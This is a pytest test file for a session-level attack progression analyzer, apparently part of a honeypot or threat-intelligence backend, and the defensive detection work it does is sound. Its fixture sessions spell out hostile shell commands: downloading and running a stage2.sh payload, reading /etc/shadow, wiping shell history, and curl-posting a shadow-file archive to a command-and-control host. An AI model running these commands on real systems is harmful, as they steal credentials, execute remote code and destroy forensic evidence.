"""
Automated Unit and Integration Tests for Session-Level Attack Progression and Behavioural Analysis.

Covers:
- Benign sessions (ensuring no false positives or false progression)
- Isolated suspicious commands (distinguishing isolated probes from campaigns)
- Multi-stage attack sequences (Recon -> Enum -> CredAccess -> PrivEsc -> Execution -> Persistence -> Defense Evasion -> Exfiltration)
- Suspicious multi-command combinations (staging + chmod + exec, SUID search + exploit, log wiping)
- Skipped stages and stage revisits (non-linear adversary progression)
- Directly observed vs Inferred stages distinction
- Explainability and supporting command evidence retention
- Database persistence and FastAPI endpoints
"""
import uuid
import pytest
from httpx import AsyncClient

from backend.cti.progression_analyzer import progression_analyzer, AttackProgressionAnalyzer
from backend.database.repository import SQLiteRepository
from backend.database.models import Base
from backend.database.connection import engine, init_db


@pytest.fixture
def analyzer() -> AttackProgressionAnalyzer:
    return AttackProgressionAnalyzer()


def test_benign_session_does_not_trigger_attack_sequence(analyzer: AttackProgressionAnalyzer):
    """
    Verifies that benign administrative or user commands do not trigger
    an attack progression or mark the session as a meaningful attack sequence.
    """
    commands = [
        {"command": "pwd", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:00"},
        {"command": "ls -la", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:05"},
        {"command": "echo 'Hello World'", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:10"},
        {"command": "date", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:15"},
    ]

    report = analyzer.analyze_commands("benign-session-1", commands)

    assert report.session_id == "benign-session-1"
    assert report.total_commands == 4
    assert report.assessment.is_meaningful_attack_sequence is False
    assert report.assessment.progression_level == "Benign / Informational"
    assert report.assessment.current_posture == "Harmless / Standard Shell Navigation"
    assert len(report.stages) == 0
    assert len(report.suspicious_combinations) == 0


def test_isolated_suspicious_probe_distinguished_from_attack_sequence(analyzer: AttackProgressionAnalyzer):
    """
    Verifies that an isolated suspicious command (e.g. single `whoami` or `id`)
    surrounded by benign commands is NOT classified as a meaningful attack campaign.
    """
    commands = [
        {"command": "pwd", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:00"},
        {"command": "whoami", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "classification_confidence": 0.70, "timestamp": "2026-11-21T10:00:04"},
        {"command": "ls", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:10"},
    ]

    report = analyzer.analyze_commands("probe-session-1", commands)

    assert report.assessment.is_meaningful_attack_sequence is False
    assert report.assessment.current_posture == "Isolated Suspicious Probe"
    assert "Isolated suspicious probe" in report.assessment.summary or "isolated suspicious probe" in report.assessment.summary
    assert len(report.stages) == 1
    assert report.stages[0].stage == "reconnaissance"
    assert report.stages[0].evidence_commands == ["whoami"]
    assert len(report.suspicious_combinations) == 0


def test_multi_stage_attack_sequence_recon_privesc_persistence(analyzer: AttackProgressionAnalyzer):
    """
    Verifies multi-stage attack progression across Reconnaissance -> Privilege Escalation -> Persistence.
    """
    commands = [
        {"command": "whoami", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "timestamp": "2026-11-21T10:00:00"},
        {"command": "uname -a", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "timestamp": "2026-11-21T10:00:05"},
        {"command": "sudo -l", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "timestamp": "2026-11-21T10:00:15"},
        {"command": "crontab -e", "attack_category": "persistence", "attack_label": "Persistence", "mitre_tactic_id": "TA0003", "timestamp": "2026-11-21T10:00:30"},
    ]

    report = analyzer.analyze_commands("attack-session-full", commands)

    assert report.assessment.is_meaningful_attack_sequence is True
    assert report.assessment.progression_level == "Post-Exploitation & Persistence"
    assert len(report.behavioural_shifts) >= 2

    # Check observed stages
    observed_stage_names = {s.stage for s in report.stages if not s.is_inferred}
    assert "reconnaissance" in observed_stage_names
    assert "privilege_escalation" in observed_stage_names
    assert "persistence" in observed_stage_names

    # Check evidence commands
    recon_stg = next(s for s in report.stages if s.stage == "reconnaissance")
    assert "whoami" in recon_stg.evidence_commands
    assert "uname -a" in recon_stg.evidence_commands

    priv_stg = next(s for s in report.stages if s.stage == "privilege_escalation")
    assert "sudo -l" in priv_stg.evidence_commands


def test_suspicious_combination_payload_staging_and_execution(analyzer: AttackProgressionAnalyzer):
    """
    Detects download + chmod + execution workflow pattern across stages.
    """
    commands = [
        {"command": "wget http://198.51.100.50/stage2.sh -O /tmp/stage2.sh", "attack_category": "payload_delivery", "attack_label": "Payload Delivery", "mitre_tactic_id": "TA0001", "timestamp": "2026-11-21T10:00:00"},
        {"command": "chmod +x /tmp/stage2.sh", "attack_category": "defense_evasion", "attack_label": "Defense Evasion", "mitre_tactic_id": "TA0005", "timestamp": "2026-11-21T10:00:05"},
        {"command": "/tmp/stage2.sh", "attack_category": "execution", "attack_label": "Execution", "mitre_tactic_id": "TA0002", "timestamp": "2026-11-21T10:00:10"},
    ]

    report = analyzer.analyze_commands("combo-staging-session", commands)

    combo_names = [c.pattern_name for c in report.suspicious_combinations]
    assert any("Payload Staging & Execution" in name for name in combo_names)
    staging_combo = next(c for c in report.suspicious_combinations if "Payload Staging & Execution" in c.pattern_name)
    assert staging_combo.severity == "HIGH"
    assert len(staging_combo.matched_commands) >= 2


def test_suspicious_combination_anti_forensics_log_cleanup(analyzer: AttackProgressionAnalyzer):
    """
    Detects defense evasion / anti-forensics history clearing commands.
    """
    commands = [
        {"command": "cat /etc/shadow", "attack_category": "credential_access", "attack_label": "Credential Access", "mitre_tactic_id": "TA0006", "timestamp": "2026-11-21T10:00:00"},
        {"command": "history -c && rm -f ~/.bash_history", "attack_category": "defense_evasion", "attack_label": "Defense Evasion", "mitre_tactic_id": "TA0005", "timestamp": "2026-11-21T10:00:05"},
    ]

    report = analyzer.analyze_commands("evasion-session", commands)

    combo_names = [c.pattern_name for c in report.suspicious_combinations]
    assert any("Anti-Forensics & Defense Evasion Log Cleanup" in name for name in combo_names)
    assert report.assessment.is_meaningful_attack_sequence is True


def test_stage_skipping_detection(analyzer: AttackProgressionAnalyzer):
    """
    Detects when an attacker jumps directly into privilege escalation
    without prior reconnaissance or enumeration.
    """
    commands = [
        {"command": "sudo -l", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "timestamp": "2026-11-21T10:00:00"},
        {"command": "sudo su", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "timestamp": "2026-11-21T10:00:05"},
    ]

    report = analyzer.analyze_commands("skipped-stages-session", commands)

    assert "reconnaissance" in report.skipped_stages or "enumeration" in report.skipped_stages


def test_stage_revisiting_detection(analyzer: AttackProgressionAnalyzer):
    """
    Detects when an attacker returns to an earlier stage (e.g. reconnaissance)
    after privilege escalation (e.g. checking root identity).
    """
    commands = [
        {"command": "whoami", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "timestamp": "2026-11-21T10:00:00"},
        {"command": "sudo -l", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "timestamp": "2026-11-21T10:00:10"},
        {"command": "whoami", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "mitre_tactic_id": "TA0043", "timestamp": "2026-11-21T10:00:20"},
    ]

    report = analyzer.analyze_commands("revisit-session", commands)

    assert "reconnaissance" in report.revisited_stages
    recon_stg = next(s for s in report.stages if s.stage == "reconnaissance")
    assert recon_stg.revisit_count >= 1


def test_directly_observed_vs_inferred_stages(analyzer: AttackProgressionAnalyzer):
    """
    Ensures directly observed activities are marked is_inferred=False,
    while deduced prerequisite stages are marked is_inferred=True with supporting reason.
    """
    commands = [
        {"command": "sudo -l", "attack_category": "privilege_escalation", "attack_label": "Privilege Escalation", "mitre_tactic_id": "TA0004", "timestamp": "2026-11-21T10:00:00"},
    ]

    report = analyzer.analyze_commands("inferred-session", commands)

    direct_stages = [s for s in report.stages if not s.is_inferred]
    inferred_stages = [s for s in report.stages if s.is_inferred]

    assert any(s.stage == "privilege_escalation" for s in direct_stages)
    assert any(s.stage == "initial_access" for s in inferred_stages)

    inf_acc = next(s for s in inferred_stages if s.stage == "initial_access")
    assert inf_acc.inferred_reason is not None
    assert "Inferred valid initial session establishment" in inf_acc.inferred_reason


def test_explainability_mapping_contains_command_evidence(analyzer: AttackProgressionAnalyzer):
    """
    Verifies that the explainability payload maps every conclusion directly
    to observed command strings.
    """
    commands = [
        {"command": "cat /etc/shadow", "attack_category": "credential_access", "attack_label": "Credential Access", "mitre_tactic_id": "TA0006", "timestamp": "2026-11-21T10:00:00"},
        {"command": "tar -czvf /tmp/c.tar.gz /etc/shadow", "attack_category": "unknown", "attack_label": "Unknown", "mitre_tactic_id": "N/A", "timestamp": "2026-11-21T10:00:05"},
        {"command": "curl -X POST http://c2.org -F f=@/tmp/c.tar.gz", "attack_category": "exfiltration", "attack_label": "Exfiltration", "mitre_tactic_id": "TA0010", "timestamp": "2026-11-21T10:00:10"},
    ]

    report = analyzer.analyze_commands("explainable-session", commands)

    expl = report.explainability
    assert "progression_level" in expl
    assert "stages_evidence" in expl
    assert "meaningful_attack_sequence_verdict" in expl

    # Verify supporting commands in explainability
    all_evidence = expl["progression_level"]["supporting_commands"]
    assert "cat /etc/shadow" in all_evidence
    assert "curl -X POST http://c2.org -F f=@/tmp/c.tar.gz" in all_evidence


@pytest.mark.asyncio
async def test_repository_save_and_retrieve_progression():
    """
    Tests SQLite database persistence of attack progression records.
    """
    sid = f"prog-test-{uuid.uuid4().hex[:6]}"
    await SQLiteRepository.get_or_create_session(sid, user="test_user")

    data = {
        "first_observed_at": "2026-11-21T10:00:00",
        "last_observed_at": "2026-11-21T10:02:00",
        "total_commands": 3,
        "current_stage": "privilege_escalation",
        "stages": [{"stage": "privilege_escalation", "command_count": 1}],
        "techniques": ["T1548.003"],
        "suspicious_combinations": [],
        "behavioural_shifts": [],
        "assessment": {"primary_intent": "PrivEsc", "sophistication_level": "Novice"},
        "progression_level": "Active Exploitation / Privilege Escalation",
        "confidence": 0.85,
        "is_meaningful_attack_sequence": True,
    }

    saved = await SQLiteRepository.save_progression(sid, data)
    assert saved is not None
    assert saved.session_id == sid

    retrieved = await SQLiteRepository.get_progression(sid)
    assert retrieved is not None
    assert retrieved["session_id"] == sid
    assert retrieved["current_stage"] == "privilege_escalation"
    assert retrieved["confidence"] == 0.85
    assert retrieved["is_meaningful_attack_sequence"] is True
    assert len(retrieved["stages"]) == 1


@pytest.mark.asyncio
async def test_api_progression_endpoints(async_client: AsyncClient):
    """
    Tests GET /sessions/{session_id}/progression and POST /sessions/{session_id}/progression/analyze endpoints.
    """
    sid = f"api-prog-{uuid.uuid4().hex[:6]}"

    # Execute attack commands through terminal
    await async_client.post(
        "/api/v1/terminal/execute",
        json={"command": "whoami", "session_id": sid}
    )
    await async_client.post(
        "/api/v1/terminal/execute",
        json={"command": "sudo -l", "session_id": sid}
    )

    # 1. GET progression endpoint
    resp = await async_client.get(f"/api/v1/sessions/{sid}/progression")
    assert resp.status_code == 200
    p_data = resp.json()
    assert p_data["session_id"] == sid
    assert p_data["total_commands"] == 2
    assert "assessment" in p_data
    assert "stages" in p_data
    assert len(p_data["stages"]) >= 1

    # 2. POST analyze endpoint
    post_resp = await async_client.post(f"/api/v1/sessions/{sid}/progression/analyze")
    assert post_resp.status_code == 200
    analyzed = post_resp.json()
    assert analyzed["session_id"] == sid

    # 3. GET progressions list
    list_resp = await async_client.get("/api/v1/progressions")
    assert list_resp.status_code == 200
    prog_list = list_resp.json()
    assert any(p["session_id"] == sid for p in prog_list)
